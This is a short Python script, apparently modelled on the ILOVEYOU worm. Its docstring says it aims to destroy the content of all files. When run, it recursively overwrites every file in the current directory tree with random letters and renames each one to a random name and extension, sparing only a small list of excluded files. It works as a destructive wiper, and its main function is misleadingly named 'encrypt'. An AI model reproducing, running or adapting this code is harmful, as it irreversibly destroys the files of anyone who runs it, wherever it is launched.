

"""
In this mini project, we aim to destroy all content of all files and directories except reserved files.

Meaning, that content of all files in our current directory and files in subdirectories herein will be overridden.
Additionally, each file will be renamed to a random name and a random extension.

"""



import os
import random


# modify the file(s)/directory(ies) you would like to exclude from Love
privileged = ["desktop.ini", "ILoveYou.py"]


def get_alphabet():
    return ''.join(chr(i) for i in range(97, 123))


def get_random_number(minimum, maximum):
    return random.randint(minimum, maximum)


def get_random_string(minimum, maximum):
    length = get_random_number(minimum, maximum)
    res = ""
    for x in range(length):
        index =  get_alphabet()[get_random_number(0, 25)]
        res +=index
    return res


def encrypt_files_and_directories(directory):
    
    # List all files and directories in the given directory
    for item in os.listdir(directory):
        item_path = os.path.join(directory, item)

        # If the item is a directory, print the directory name and recurse
        if os.path.isdir(item_path):
            if item not in privileged:
                print(f"Directory: {item}")
                encrypt_files_and_directories(item_path)
        
        # Encrypt the current item if it is a file
        elif os.path.isfile(item_path):
            file_name = os.path.basename(item_path)
            
            # Ensure that the current file is not a privileged file
            if file_name not in privileged:
                try:
                    # Example code to overwrite the file with random content
                    with open(item_path, 'wb') as file:
                        content = get_random_string(50, 469)  # generate a random string
                        file.write(content.encode())  # Ensure the content is written as bytes
                    
                    # Generate new name for the current file
                    extension = "." + get_random_string(2, 3)
                    new_name = get_random_string(5, 10) + extension
                    new_item_path = os.path.join(directory, new_name)  # Full path of the new file name

                    # Rename the file with the full path
                    os.rename(item_path, new_item_path)
                    
                except Exception as e:
                    print(f"Could not read the file {file_name}. Error: {e}")



print("Process started")
encrypt_files_and_directories(os.getcwd())
print("Process ended")
